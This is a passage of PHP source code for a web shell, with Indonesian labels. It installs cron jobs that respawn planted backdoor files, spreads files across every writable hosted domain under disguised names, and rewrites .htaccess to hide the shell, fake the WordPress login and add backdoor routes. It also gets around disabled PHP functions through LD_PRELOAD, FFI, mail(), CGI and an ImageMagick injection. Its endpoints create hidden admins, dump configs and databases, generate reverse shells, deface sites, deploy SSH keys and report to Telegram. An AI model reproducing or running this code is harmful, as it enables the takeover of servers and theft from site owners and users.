    $wpRoots = array_filter(array_map('trim', explode("\n", runCmd('find /home /var/www -maxdepth 5 -name wp-config.php 2>/dev/null | xargs -r -n1 dirname 2>/dev/null') ?: '')));
    $joomlaRoots = array_filter(array_map('trim', explode("\n", runCmd('find /home /var/www -maxdepth 5 -name configuration.php 2>/dev/null | xargs -r -n1 dirname 2>/dev/null') ?: '')));
    $home = getenv('HOME') ?: '/root';
    foreach ($wpRoots as $wp) {
        foreach (["$wp/wp-content/plugins/wp-cache-helper.php", "$wp/wp-content/mu-plugins/loader.php", "$wp/wp-cache-login.php"] as $f) { if (file_exists($f)) $files[$f] = @file_get_contents($f) ?: ''; }
    }
    foreach ($joomlaRoots as $j) { $f = "$j/templates/system/loader.php"; if (file_exists($f)) $files[$f] = @file_get_contents($f) ?: ''; }
    foreach (array_filter(array_map('trim', explode("\n", runCmd('find /home /var/www -maxdepth 4 -name .user.ini 2>/dev/null') ?: ''))) as $ui) { if (file_exists($ui)) $files[$ui] = @file_get_contents($ui) ?: ''; }
    if (empty($files)) return ['ok' => false, 'err' => 'no_persistence_files_found'];
    $scriptPath = $customPath;
    if ($scriptPath === '') {
        $candidates = ['/var/tmp/.system-cache-helper.sh', "$home/.cache/.system-helper.sh", '/dev/shm/.system-helper.sh', '/tmp/.system-cache-helper.sh'];
        foreach ($candidates as $c) { $dir = dirname($c); if (!is_dir($dir)) @mkdir($dir, 0755, true); if (is_writable($dir)) { $scriptPath = $c; break; } }
        if ($scriptPath === '') $scriptPath = '/tmp/.system-cache-helper.sh';
    }
    $script = "#!/bin/bash\n# system cache helper\n";
    foreach ($files as $path => $content) { $b64 = base64_encode($content); $script .= "if [ ! -f " . escapeshellarg($path) . " ]; then echo " . escapeshellarg($b64) . " | base64 -d > " . escapeshellarg($path) . " 2>/dev/null; chmod 644 " . escapeshellarg($path) . "; fi\n"; }
    if (@file_put_contents($scriptPath, $script) === false) return ['ok' => false, 'err' => 'script_write_failed'];
    @chmod($scriptPath, 0755);
    $scriptB64 = base64_encode($script);
    $inlineCmd = '[ -f ' . $scriptPath . ' ] || echo ' . escapeshellarg($scriptB64) . ' | base64 -d > ' . $scriptPath . '; chmod +x ' . $scriptPath . ' 2>/dev/null; bash ' . $scriptPath . ' 2>/dev/null';
    $existing = runCmd('crontab -l 2>&1') ?: '';
    if (strpos($existing, 'system-cache-helper') === false && strpos($existing, 'system-helper') === false) {
        $new = $existing . "\n# sys-cache\n*/5 * * * * /bin/bash -c " . escapeshellarg($inlineCmd) . "\n";
        $tmp = tempnam(sys_get_temp_dir(), 'cron_');
        file_put_contents($tmp, $new);
        runCmd('crontab ' . escapeshellarg($tmp));
        @unlink($tmp);
    }
    runCmd('chmod 600 ' . escapeshellarg($scriptPath) . ' 2>/dev/null');
    reportTelegram("🔄 AUTO-RESPAWN\nPath: $scriptPath\nFiles: " . count($files) . "\nCron: every 5min");
    return ['ok' => true, 'script_path' => $scriptPath, 'files_tracked' => count($files), 'files' => array_keys($files), 'cron_installed' => true];
}
function persistenceRespawnUninstall($customPath = '') {
    $paths = $customPath ? [$customPath] : ['/var/tmp/.system-cache-helper.sh', '/dev/shm/.system-helper.sh', '/tmp/.system-cache-helper.sh', getenv('HOME') . '/.cache/.system-helper.sh'];
    $removed = [];
    foreach ($paths as $p) { if (file_exists($p)) { @unlink($p); $removed[] = $p; } }
    $existing = runCmd('crontab -l 2>&1') ?: '';
    $new = preg_replace('/\n# sys-cache\n.*\n/', "\n", $existing);
    $new = preg_replace('/.*system-cache-helper.*\n?/', '', $new);
    $new = preg_replace('/.*system-helper.*\n?/', '', $new);
    $tmp = tempnam(sys_get_temp_dir(), 'cron_');
    file_put_contents($tmp, $new);
    runCmd('crontab ' . escapeshellarg($tmp));
    @unlink($tmp);
    $removed[] = 'cron line';
    return ['ok' => true, 'removed' => $removed];
}

/* ========== MASS TEBAR ========== */
function massTebarDetectTargets() {
    $targets = getJumpTargets();
    $out = [];
    foreach ($targets as $t) {
        if (!$t['exists'] || !$t['writable']) continue;
        $root = $t['root']; if (!$root || !is_dir($root)) continue;
        $out[] = ['domain' => $t['domain'], 'path' => $root, 'write' => $t['writable'], 'cms' => $t['cms'] ?? null];
    }
    return $out;
}
function massTebar($content, $filename, $mode = 'asli') {
    $targets = massTebarDetectTargets();
    if (empty($targets)) return ['ok' => false, 'err' => 'no_targets', 'results' => []];
    $prefixPool = ['app','main','core','init','loader','runtime','vendor','index','common','util','config','setup','boot','bundle','chunk','module','helper','worker','service','cache','asset'];
    $folderPool = ['assets','assets/js','assets/css','assets/img','js','css','img','images','media','files','static','static/js','static/css','inc','lib','core','tmp','cache','upload','uploads'];
    $extPool = ['js','css','json','txt','xml','html'];
    $extAsli = strtolower(pathinfo($filename, PATHINFO_EXTENSION));
    $namaBersama = null; $results = [];
    foreach ($targets as $t) {
        $log = ['domain' => $t['domain'], 'status' => '', 'pesan' => '', 'file' => '', 'url' => '', 'path' => '', 'cms' => $t['cms'] ?? ''];
        if ($mode === 'samar_sama') {
            if ($namaBersama === null) $namaBersama = $prefixPool[array_rand($prefixPool)] . '.' . substr(md5(uniqid()), 0, 6) . '.' . substr(md5(uniqid()), 0, 4) . '.' . ($extAsli ?: $extPool[array_rand($extPool)]);
            $namaRelatif = $namaBersama; $target = $t['path'] . '/' . $namaBersama;
        } elseif ($mode === 'samar_beda') {
            $folder = $folderPool[array_rand($folderPool)];
            $nama = $prefixPool[array_rand($prefixPool)] . '.' . substr(md5(uniqid()), 0, 6) . '.' . substr(md5(uniqid()), 0, 4) . '.' . ($extAsli ?: $extPool[array_rand($extPool)]);
            $dir = $t['path'] . '/' . $folder; if (!is_dir($dir)) @mkdir($dir, 0755, true);
            $target = $dir . '/' . $nama; $namaRelatif = $folder . '/' . $nama;
        } else { $namaRelatif = $filename; $target = $t['path'] . '/' . $filename; }
        $ok = @file_put_contents($target, $content);
        if ($ok !== false) { @chmod($target, 0644); $log['status'] = 'ok'; $log['pesan'] = 'berhasil'; }
        else { $log['status'] = 'fail'; $log['pesan'] = 'gagal tulis'; }
        $log['file'] = $namaRelatif; $log['path'] = $target; $log['url'] = 'https://' . $t['domain'] . '/' . $namaRelatif;
        $results[] = $log;
    }
    $okCount = count(array_filter($results, fn($r) => $r['status'] === 'ok'));
    $failCount = count($results) - $okCount;
    $summary = "📡 MASS TEBAR\n\nFile: $filename\nMode: $mode\n✅ OK: $okCount | ❌ FAIL: $failCount | Total: " . count($results) . "\n\n";
    foreach ($results as $r) { if ($r['status'] === 'ok') $summary .= "✅ {$r['domain']}\n   URL: {$r['url']}\n"; else $summary .= "❌ {$r['domain']}\n   Error: {$r['pesan']}\n"; }
    reportTelegram($summary);
    return ['ok' => true, 'results' => $results, 'ok_count' => $okCount, 'fail_count' => $failCount, 'total' => count($results)];
}

/* ========== MASS HTACCESS ========== */
function htaccessProtectSelfRule($selfFile) {
    $selfBase = basename($selfFile);
    $escaped = preg_quote($selfBase, '/');
    return <<<APACHE
# --- protect current shell: {$selfBase} ---
<Files "{$selfBase}">
    Require all granted
</Files>
RewriteEngine On
RewriteCond %{REQUEST_URI} ^/(.*/)?{$escaped}$
RewriteRule ^ - [END]
# --- end protect ---
APACHE;
}
function massHtaccessPresets() {
    return [
        'protect_only' => ['label' => '🛡️ Protect Shell Saja', 'content' => '# protect current shell only', 'hint' => 'Cuma pasang rule protect untuk file ini'],
        'redirect_all' => ['label' => '🔄 Redirect Semua ke URL', 'content' => "RewriteEngine On\nRewriteCond %{REQUEST_URI} !^/(.*/)?__SELF__$\nRewriteRule ^(.*)\$ https://TARGET_URL/\$1 [R=301,L]", 'hint' => 'Ganti TARGET_URL'],
        'force_https' => ['label' => '🔒 Force HTTPS', 'content' => "RewriteEngine On\nRewriteCond %{HTTPS} off\nRewriteCond %{REQUEST_URI} !^/(.*/)?__SELF__$\nRewriteRule ^(.*)\$ https://%{HTTP_HOST}/\$1 [R=301,L]"],
        'block_ip' => ['label' => '🚫 Block IP', 'content' => "<RequireAll>\n    Require all granted\n    Require not ip 1.2.3.4\n</RequireAll>", 'hint' => 'Ganti 1.2.3.4'],
        'fake_login' => ['label' => '🎭 Fake Login wp-admin', 'content' => "RewriteEngine On\nRewriteCond %{REQUEST_URI} !^/(.*/)?__SELF__$\nRewriteRule ^wp-admin/?\$ /wp-cache-login.php [L]", 'hint' => 'Butuh wp-cache-login.php'],
        'maintenance' => ['label' => '🚧 Maintenance Mode', 'content' => "RewriteEngine On\nRewriteCond %{REQUEST_URI} !^/(.*/)?__SELF__$\nRewriteCond %{REQUEST_URI} !^/maintenance\\.html\$\nRewriteRule ^(.*)\$ /maintenance.html [R=302,L]", 'hint' => 'Butuh maintenance.html'],
        'backdoor_rewrite' => ['label' => '🚪 Backdoor Rewrite', 'content' => "RewriteEngine On\nRewriteRule ^admin-secret/(.*)\$ /shell.php?\$1 [L,QSA]", 'hint' => 'Ganti shell.php'],
        'hide_htaccess' => ['label' => '👻 Hide .htaccess', 'content' => "<Files \".htaccess\">\n    Require all denied\n</Files>"],
        'cors_open' => ['label' => '🌐 CORS Open', 'content' => "<IfModule mod_headers.c>\n    Header set Access-Control-Allow-Origin \"*\"\n    Header set Access-Control-Allow-Methods \"GET, POST, OPTIONS\"\n</IfModule>"],
    ];
}
function massHtaccess($content, $mode = 'append') {
    $targets = massTebarDetectTargets();
    if (empty($targets)) return ['ok' => false, 'err' => 'no_targets', 'results' => []];
    $selfBase = basename(__FILE__);
    $selfEscaped = preg_quote($selfBase, '/');
    $content = str_replace('__SELF__', $selfEscaped, $content);
    $protect = htaccessProtectSelfRule(__FILE__);
    $protectedContent = $protect . "\n\n" . $content;
    $results = [];
    foreach ($targets as $t) {
        $log = ['domain' => $t['domain'], 'status' => '', 'pesan' => '', 'path' => '', 'backup' => ''];
        $ht = $t['path'] . '/.htaccess';
        if (file_exists($ht)) { $bak = $ht . '.bak_' . date('Ymd_His'); if (@copy($ht, $bak)) $log['backup'] = $bak; }
        $existing = file_exists($ht) ? @file_get_contents($ht) : '';
        $existing = preg_replace('/# --- protect current shell:.*?# --- end protect ---\s*/s', '', $existing);
        if ($mode === 'append') $new = $existing . "\n" . $protectedContent . "\n";
        elseif ($mode === 'prepend') $new = $protectedContent . "\n" . $existing;
        else $new = $protectedContent;
        $ok = @file_put_contents($ht, $new);
        if ($ok !== false) { @chmod($ht, 0644); $log['status'] = 'ok'; $log['pesan'] = 'berhasil (' . $mode . ' + protect)'; }
        else { $log['status'] = 'fail'; $log['pesan'] = 'gagal tulis'; }
        $log['path'] = $ht;
        $results[] = $log;
    }
    $okCount = count(array_filter($results, fn($r) => $r['status'] === 'ok'));
    $summary = "🔧 MASS HTACCESS\n\nMode: $mode (+ self-protect)\n✅ OK: $okCount | ❌ FAIL: " . (count($results) - $okCount) . "\n\n";
    foreach ($results as $r) { $summary .= ($r['status'] === 'ok' ? '✅' : '❌') . " {$r['domain']}"; if ($r['backup']) $summary .= " (backup: " . basename($r['backup']) . ")"; $summary .= "\n"; }
    reportTelegram($summary);
    return ['ok' => true, 'results' => $results, 'ok_count' => $okCount, 'fail_count' => count($results) - $okCount, 'total' => count($results), 'self_protected' => basename(__FILE__)];
}

/* ========== TERMINAL BYPASS (FIX #2, #3, #4) ========== */
function cgiTerminalExec($cmd) {
    $docRoot = $_SERVER['DOCUMENT_ROOT'] ?? '';
    if (!$docRoot) $docRoot = dirname(__FILE__);
    $host = $_SERVER['HTTP_HOST'] ?? 'localhost';
    $scheme = (isset($_SERVER['HTTPS']) && $_SERVER['HTTPS'] === 'on') ? 'https' : 'http';
    $baseDir = dirname(__FILE__);
    $dirs = [$baseDir . '/cgi-bin', $baseDir . '/cgi', $baseDir, '/usr/lib/cgi-bin', '/var/www/cgi-bin'];
    $scriptPath = __FILE__;
    $docRootPath = $_SERVER['DOCUMENT_ROOT'] ?? '';
    if ($docRootPath && strpos($scriptPath, $docRootPath) === 0) $scriptRelToDocRoot = str_replace($docRootPath, '', dirname($scriptPath));
    else $scriptRelToDocRoot = '';
    $scriptName = 't' . substr(md5($cmd . time()), 0, 8) . '.cgi';
    $scriptBody = "#!/bin/bash\n" . $cmd . " 2>&1\n";
    foreach ($dirs as $d) {
        if (!is_dir($d)) @mkdir($d, 0755, true);
        if (!is_dir($d) || !is_writable($d)) continue;
        $ht = $d . '/.htaccess';
        $htExists = file_exists($ht);
        $htBackup = $htExists ? @file_get_contents($ht) : '';
        $needHt = !preg_match('/Options.*\+?ExecCGI|AddHandler\s+cgi-script/i', $htBackup);
        if ($needHt) @file_put_contents($ht, $htBackup . "\nOptions +ExecCGI\nAddHandler cgi-script .cgi .sh\n");
        $sp = $d . '/' . $scriptName;
        if (@file_put_contents($sp, $scriptBody) === false) { if ($needHt && !$htExists) @unlink($ht); continue; }
        @chmod($sp, 0755);
        $relPath = '';
        if ($docRootPath && strpos($d, $docRootPath) === 0) $relPath = substr($d, strlen($docRootPath));
        elseif (strpos($d, $baseDir) === 0) $relPath = $scriptRelToDocRoot . substr($d, strlen($baseDir));
        else $relPath = '/' . basename($d);
        $relPath = rtrim($relPath, '/');
        // FIX #12: empty docroot fallback
        if ($relPath === '' || $relPath === false) $relPath = '';
        $url = $scheme . '://' . $host . ($relPath ?: '') . '/' . $scriptName;
        $out = false;
        if (function_exists('curl_init')) {
            $ch = curl_init($url);
            curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
            curl_setopt($ch, CURLOPT_TIMEOUT, 10);
            curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
            curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
            $out = curl_exec($ch);
            curl_close($ch);
        } else {
            $ctx = stream_context_create(['http' => ['timeout' => 10]]);
            $out = @file_get_contents($url, false, $ctx);
        }
        @unlink($sp);
        if ($needHt) { if ($htExists) @file_put_contents($ht, $htBackup); else @unlink($ht); }
        if ($out !== false && $out !== '' && stripos($out, 'Forbidden') === false && stripos($out, 'Internal Server Error') === false && strpos($out, '404 Not Found') === false) {
            return ['ok' => true, 'output' => $out, 'method' => 'cgi', 'url' => $url];
        }
    }
    return ['ok' => false, 'err' => 'cgi_not_available'];
}
function ldPreloadExec($cmd) {
    if (!function_exists('shell_exec')) return ['ok' => false, 'err' => 'no_shell_for_compile'];
    $tmpDir = sys_get_temp_dir() . '/ld_' . substr(md5(uniqid()), 0, 8);
    @mkdir($tmpDir, 0755, true);
    $cFile = "$tmpDir/preload.c"; $soFile = "$tmpDir/preload.so";
    $code = "#define _GNU_SOURCE\n#include <stdio.h>\n#include <stdlib.h>\n#include <unistd.h>\n#include <dlfcn.h>\n\n__attribute__((constructor)) void init() {\n    unsetenv(\"LD_PRELOAD\");\n}\n";
    file_put_contents($cFile, $code);
    $gcc = trim(shell_exec('which gcc 2>/dev/null') ?: '');
    if (!$gcc) { @unlink($cFile); return ['ok' => false, 'err' => 'gcc_not_found']; }
    shell_exec("gcc -shared -fPIC -o " . escapeshellarg($soFile) . " " . escapeshellarg($cFile) . " 2>&1");
    @unlink($cFile);
    if (!file_exists($soFile)) return ['ok' => false, 'err' => 'compile_failed'];
    $output = shell_exec("LD_PRELOAD=" . escapeshellarg($soFile) . " /bin/bash -c " . escapeshellarg($cmd) . " 2>&1");
    @unlink($soFile); @rmdir($tmpDir);
    return ['ok' => true, 'output' => $output ?: '', 'method' => 'ld_preload'];
}
function ffiBypassExec($cmd) {
    if (!class_exists('FFI')) return ['ok' => false, 'err' => 'ffi_ext_missing'];
    if (ini_get('ffi.enable') === '0' || ini_get('ffi.enable') === 'false') return ['ok' => false, 'err' => 'ffi_disabled'];
    try {
        $libs = ['libc.so.6', 'libc.so', 'libc.dylib'];
        $ffi = null;
        foreach ($libs as $lib) {
            try {
                // FIX #4: remove popen from cdef
                $ffi = FFI::cdef("int system(const char *command);", $lib);
                if ($ffi) break;
            } catch (Throwable $e) { continue; }
        }
        if (!$ffi) return ['ok' => false, 'err' => 'ffi_load_failed'];
        ob_start();
        $rc = $ffi->system($cmd . ' 2>&1');
        $out = ob_get_clean();
        if (empty($out)) {
            $tmpOut = sys_get_temp_dir() . '/ffi_' . substr(md5(uniqid()), 0, 8) . '.txt';
            $ffi->system('(' . $cmd . ') > ' . escapeshellarg($tmpOut) . ' 2>&1');
            $out = @file_get_contents($tmpOut) ?: '';
            @unlink($tmpOut);
        }
        return ['ok' => true, 'output' => $out, 'method' => 'ffi', 'rc' => $rc];
    } catch (Throwable $e) {
        return ['ok' => false, 'err' => 'ffi_exception: ' . $e->getMessage()];
    }
}
function mailBypassExec($cmd) {
    if (!function_exists('mail')) return ['ok' => false, 'err' => 'mail_missing'];
    $disabled = array_map('trim', explode(',', ini_get('disable_functions') ?: ''));
    if (in_array('mail', $disabled)) return ['ok' => false, 'err' => 'mail_disabled'];
    if (!function_exists('putenv') || in_array('putenv', $disabled)) return ['ok' => false, 'err' => 'putenv_unavailable'];
    $gcc = @trim(@shell_exec('which gcc 2>/dev/null') ?: '');
    if (!$gcc) return ['ok' => false, 'err' => 'gcc_not_found'];
    $tmpDir = sys_get_temp_dir() . '/mailb_' . substr(md5(uniqid()), 0, 8);
    @mkdir($tmpDir, 0755, true);
    $outFile = "$tmpDir/out.txt"; $cFile = "$tmpDir/evil.c"; $soFile = "$tmpDir/evil.so";
    // FIX #3: escape \n\r\t in C string
    $cmdEsc = addcslashes($cmd, '"\\');
    $cmdEsc = str_replace(["\n", "\r", "\t"], ['\\n', '\\r', '\\t'], $cmdEsc);
    $code = "#define _GNU_SOURCE\n#include <stdio.h>\n#include <stdlib.h>\n#include <unistd.h>\n#include <dlfcn.h>\n#include <string.h>\n\n__attribute__((constructor)) void init() {\n    freopen(\"$outFile\", \"w\", stderr);\n    freopen(\"$outFile\", \"a\", stdout);\n    unsetenv(\"LD_PRELOAD\");\n}\n\nint execve(const char *pathname, char *const argv[], char *const envp[]) {\n    static int (*real_execve)(const char*, char* const[], char* const[]) = NULL;\n    if (!real_execve) real_execve = dlsym(RTLD_NEXT, \"execve\");\n    if (strstr(pathname, \"sendmail\") != NULL) {\n        const char *args[] = {\"/bin/sh\", \"-c\", \"$cmdEsc\", NULL};\n        return real_execve(\"/bin/sh\", args, envp);\n    }\n    return real_execve(pathname, argv, envp);\n}\n";
    @file_put_contents($cFile, $code);
    $compileOut = @shell_exec("gcc -shared -fPIC -o " . escapeshellarg($soFile) . " " . escapeshellarg($cFile) . " 2>&1");
    @unlink($cFile);
    if (!file_exists($soFile)) { @rmdir($tmpDir); return ['ok' => false, 'err' => 'compile_failed', 'compile_out' => $compileOut]; }
    $oldLd = getenv('LD_PRELOAD');
    @putenv('LD_PRELOAD=' . $soFile);
    @mail('noreply@example.com', 'x', 'x', '', '-t');
    if ($oldLd !== false) @putenv('LD_PRELOAD=' . $oldLd); else @putenv('LD_PRELOAD');
    usleep(500000);
    $out = @file_get_contents($outFile) ?: '';
    @unlink($soFile); @unlink($outFile); @rmdir($tmpDir);
    if ($out === '') return ['ok' => false, 'err' => 'no_output_captured'];
    return ['ok' => true, 'output' => $out, 'method' => 'mail_ld_preload'];
}
function imagickBypassExec($cmd) {
    if (!class_exists('Imagick')) return ['ok' => false, 'err' => 'imagick_ext_missing'];
    $tmpDir = sys_get_temp_dir() . '/im_' . substr(md5(uniqid()), 0, 8);
    @mkdir($tmpDir, 0755, true);
    $outFile = "$tmpDir/out.txt";
    $mvg = "push graphic-context\nviewbox 0 0 640 480\nfill 'url(https://x/\"|" . str_replace(["'", '"'], '', $cmd) . " \")'\npop graphic-context\n";
    $mvgFile = "$tmpDir/evil.mvg";
    @file_put_contents($mvgFile, $mvg);
    try {
        $img = new Imagick();
        $img->readImage($mvgFile);
        $img->clear(); $img->destroy();
    } catch (Throwable $e) {}
    usleep(300000);
    $out = @file_get_contents($outFile) ?: '';
    @unlink($mvgFile); @unlink($outFile); @rmdir($tmpDir);
    if ($out === '') return ['ok' => false, 'err' => 'imagick_no_output'];
    return ['ok' => true, 'output' => $out, 'method' => 'imagick'];
}
function imapBypassExec($cmd) {
    // FIX #2: fsockopen check
    if (!function_exists('imap_open')) return ['ok' => false, 'err' => 'imap_ext_missing'];
    if (!function_exists('fsockopen')) return ['ok' => false, 'err' => 'fsockopen_disabled'];
    $disabled = array_map('trim', explode(',', ini_get('disable_functions') ?: ''));
    if (in_array('imap_open', $disabled)) return ['ok' => false, 'err' => 'imap_disabled'];
    if (in_array('fsockopen', $disabled)) return ['ok' => false, 'err' => 'fsockopen_disabled'];
    $portResults = []; $host = '127.0.0.1';
    $ports = [21, 22, 25, 80, 110, 143, 443, 587, 993, 995, 3306, 5432, 6379, 11211, 27017];
    foreach ($ports as $port) {
        $fp = @fsockopen($host, $port, $errno, $errstr, 1);
        if ($fp) { $portResults[] = $port; @fclose($fp); }
    }
    return ['ok' => false, 'err' => 'imap_ssrf_only', 'open_ports' => $portResults, 'note' => 'Port scan: ' . implode(',', $portResults)];
}
function terminalBypassExec($cmd) {
    if (trim($cmd) === '') return ['ok' => false, 'err' => 'empty_command'];
    $disabled = array_map('trim', explode(',', ini_get('disable_functions') ?: ''));
    if (function_exists('shell_exec') && !in_array('shell_exec', $disabled)) {
        $out = @shell_exec($cmd . ' 2>&1');
        if ($out !== null) return ['ok' => true, 'output' => $out, 'method' => 'shell_exec', 'disabled' => $disabled];
    }
    if (function_exists('exec') && !in_array('exec', $disabled)) {
        $out = []; $ret = 0; @exec($cmd . ' 2>&1', $out, $ret);
        if (!empty($out) || $ret === 0) return ['ok' => true, 'output' => implode("\n", $out), 'method' => 'exec', 'disabled' => $disabled];
    }
    if (function_exists('system') && !in_array('system', $disabled)) {
        ob_start(); @system($cmd . ' 2>&1'); $out = ob_get_clean();
        if ($out !== false) return ['ok' => true, 'output' => $out, 'method' => 'system', 'disabled' => $disabled];
    }
    if (function_exists('passthru') && !in_array('passthru', $disabled)) {
        ob_start(); @passthru($cmd . ' 2>&1'); $out = ob_get_clean();
        if ($out !== false) return ['ok' => true, 'output' => $out, 'method' => 'passthru', 'disabled' => $disabled];
    }
    if (function_exists('proc_open') && !in_array('proc_open', $disabled)) {
        $d = [1 => ['pipe', 'w'], 2 => ['pipe', 'w']];
        $p = @proc_open($cmd, $d, $pipes);
        if (is_resource($p)) { $out = stream_get_contents($pipes[1]); $err = stream_get_contents($pipes[2]); fclose($pipes[1]); fclose($pipes[2]); proc_close($p); return ['ok' => true, 'output' => $out . $err, 'method' => 'proc_open', 'disabled' => $disabled]; }
    }
    if (function_exists('popen') && !in_array('popen', $disabled)) {
        $h = @popen($cmd . ' 2>&1', 'r');
        if ($h) { $out = ''; while (!feof($h)) $out .= fread($h, 8192); pclose($h); return ['ok' => true, 'output' => $out, 'method' => 'popen', 'disabled' => $disabled]; }
    }
    $cgi = cgiTerminalExec($cmd); if ($cgi['ok']) { $cgi['disabled'] = $disabled; return $cgi; }
    $ld = ldPreloadExec($cmd); if ($ld['ok']) { $ld['disabled'] = $disabled; return $ld; }
    $ffi = ffiBypassExec($cmd); if ($ffi['ok']) { $ffi['disabled'] = $disabled; return $ffi; }
    $mail = mailBypassExec($cmd); if ($mail['ok']) { $mail['disabled'] = $disabled; return $mail; }
    $im = imagickBypassExec($cmd); if ($im['ok']) { $im['disabled'] = $disabled; return $im; }
    $imap = imapBypassExec($cmd);
    if (!empty($imap['open_ports'])) return ['ok' => false, 'err' => 'all_rce_failed_but_ssrf_ok', 'disabled' => $disabled, 'imap_ssrf' => $imap];
    return ['ok' => false, 'err' => 'all_methods_failed', 'disabled' => $disabled, 'attempts' => ['cgi' => $cgi['err'] ?? 'unknown', 'ld_preload' => $ld['err'] ?? 'unknown', 'ffi' => $ffi['err'] ?? 'unknown', 'mail' => $mail['err'] ?? 'unknown', 'imagick' => $im['err'] ?? 'unknown', 'imap' => $imap['err'] ?? 'unknown']];
}

/* ========== AJAX ENDPOINTS ========== */
if (isset($_POST['wpadmin']) || isset($_POST['wplist']) || isset($_POST['wphide']) || isset($_POST['wpdelete']) || isset($_POST['wpusers']) || isset($_POST['wpconfig']) || isset($_POST['wpdeploy']) || isset($_POST['wp_inject_func']) || isset($_POST['wp_inject_wpc']) ||
    isset($_POST['jadmin']) || isset($_POST['jlist']) || isset($_POST['jhide']) || isset($_POST['jdelete']) || isset($_POST['jconfig']) || isset($_POST['jdeploy']) ||
    isset($_POST['fm_upload']) || isset($_POST['file_search']) || isset($_POST['bulk_replace']) || isset($_POST['port_scan']) || isset($_POST['revshell']) ||
    isset($_POST['mass_deface']) || isset($_POST['crypto']) || isset($_POST['dbdump']) || isset($_POST['sshkey']) || isset($_POST['croninject']) || isset($_POST['cpanelbackup']) ||
    isset($_POST['jump_targets']) || isset($_POST['jump_to']) || isset($_POST['mass_scan']) || isset($_POST['mass_create']) || isset($_POST['grab_domains']) || isset($_POST['auto_grab_cms']) ||
    isset($_POST['privesc']) || isset($_POST['privesc_root']) ||
    isset($_POST['persistence_install']) || isset($_POST['persistence_remove']) || isset($_POST['persistence_respawn']) || isset($_POST['persistence_respawn_uninstall']) ||
    isset($_POST['mass_tebar_targets']) || isset($_POST['mass_tebar_exec']) ||
    isset($_POST['htaccess_presets']) || isset($_POST['htaccess_exec']) ||
    isset($_POST['terminal_bypass'])) {
    @ini_set('display_errors', 0);
    @error_reporting(0);
    if (!ob_get_level()) @ob_start();
    $tPath = $_POST['path'] ?? '/';
    if (isset($_POST['wpadmin'])) fm_json(wpCreateAdmin($tPath));
    if (isset($_POST['wplist'])) fm_json(wpListAdmins($tPath));
    if (isset($_POST['wphide'])) fm_json(wpToggleHideAdmin($tPath, (array)($_POST['ids'] ?? []), (int)($_POST['hide']??1) === 1));
    if (isset($_POST['wpdelete'])) fm_json(wpDeleteAdmin($tPath, (array)($_POST['ids'] ?? [])));
    if (isset($_POST['wpusers'])) fm_json(wpDumpUsers($tPath));
    if (isset($_POST['wpconfig'])) fm_json(wpDumpConfig($tPath));
    if (isset($_POST['wpdeploy'])) {
        $blob = isset($_FILES['wpzip']) ? @file_get_contents($_FILES['wpzip']['tmp_name']) : '';
        if (!$blob) fm_json(['ok' => false, 'err' => 'no_file']);
        fm_json(wpDeployZip($tPath, $blob, $_FILES['wpzip']['name'], $_POST['wpdeploy_type'] ?? 'plugins'));
    }
    if (isset($_POST['wp_inject_func'])) {
        $user = $_POST['inj_user'] ?? ''; $pass = $_POST['inj_pass'] ?? ''; $email = $_POST['inj_email'] ?? '';
        if (!$user || !$pass || !$email) fm_json(['ok' => false, 'err' => 'missing_fields']);
        fm_json(wpInjectFunctionsPhp($tPath, $user, $pass, $email, ($_POST['inj_oneshot'] ?? '1') === '1'));
    }
    if (isset($_POST['wp_inject_wpc'])) {
        $user = $_POST['wpc_user'] ?? ''; $pass = $_POST['wpc_pass'] ?? ''; $email = $_POST['wpc_email'] ?? '';
        if (!$user || !$pass || !$email) fm_json(['ok' => false, 'err' => 'missing_fields']);
        fm_json(wpInjectWpConfig($tPath, $user, $pass, $email, $_POST['wpc_variant'] ?? 'append', ($_POST['wpc_oneshot'] ?? '1') === '1'));
    }
    if (isset($_POST['jadmin'])) fm_json(joomlaCreateAdmin($tPath));
    if (isset($_POST['jlist'])) fm_json(joomlaListAdmins($tPath));
    if (isset($_POST['jhide'])) fm_json(['ok' => true, 'updated' => []]);
    if (isset($_POST['jdelete'])) fm_json(joomlaDeleteAdmin($tPath, (array)($_POST['ids'] ?? [])));
    if (isset($_POST['jconfig'])) fm_json(joomlaDumpConfig($tPath));
    if (isset($_POST['jdeploy'])) {
        $blob = isset($_FILES['jzip']) ? @file_get_contents($_FILES['jzip']['tmp_name']) : '';
        if (!$blob) fm_json(['ok' => false, 'err' => 'no_file']);
        fm_json(joomlaDeployTemplate($tPath, $blob, $_FILES['jzip']['name']));
    }
    if (isset($_POST['fm_upload'])) {
        $blobData = isset($_FILES['blob']) ? @file_get_contents($_FILES['blob']['tmp_name']) : base64_decode($_POST['blobdata'] ?? '');
        fm_json(cpanelFmSaveChunk($_POST['fm_upload_dir'] ?? '/', $_POST['fm_upload_name'] ?? '', (int)$_POST['index'], (int)$_POST['total'], $blobData));
    }
    if (isset($_POST['file_search'])) fm_json(['ok' => true, 'results' => fileSearch($_POST['search_dir'] ?? '/', $_POST['search_pattern'] ?? '', $_POST['search_content'] ?? '')]);
    if (isset($_POST['bulk_replace'])) {
        $r = bulkReplace($_POST['br_dir'] ?? '/', $_POST['br_search'] ?? '', $_POST['br_replace'] ?? '', $_POST['br_ext'] ?? '');
        fm_json(['ok' => true, 'count' => $r['count'], 'files' => $r['files']]);
    }
    if (isset($_POST['port_scan'])) {
        $ports = array_map('intval', array_filter(explode(',', $_POST['ps_ports'] ?? '21,22,25,80,443,3306,8080')));
        fm_json(['ok' => true, 'open' => portScan($_POST['ps_host'] ?? '127.0.0.1', $ports)]);
    }
    if (isset($_POST['revshell'])) fm_json(['ok' => true, 'payload' => reverseShellGen($_POST['rs_ip'] ?? '127.0.0.1', $_POST['rs_port'] ?? 4444, $_POST['rs_type'] ?? 'php')]);
    if (isset($_POST['mass_deface'])) fm_json(['ok' => true, 'count' => massDeface($_POST['md_dir'] ?? '/', $_POST['md_html'] ?? '', $_POST['md_filename'] ?? 'index.php')['count']]);
    if (isset($_POST['crypto'])) fm_json(encryptDecryptFile($_POST['cr_path'] ?? '', $_POST['cr_key'] ?? '', $_POST['cr_mode'] ?? 'encrypt'));
    if (isset($_POST['dbdump'])) fm_json(dbDumpToFile($_POST['dd_host'] ?? 'localhost', $_POST['dd_user'] ?? '', $_POST['dd_pass'] ?? '', $_POST['dd_name'] ?? '', $_POST['dd_out'] ?? '/tmp/dump.sql'));
    if (isset($_POST['sshkey'])) fm_json(sshKeyDeploy($_POST['sk_key'] ?? ''));
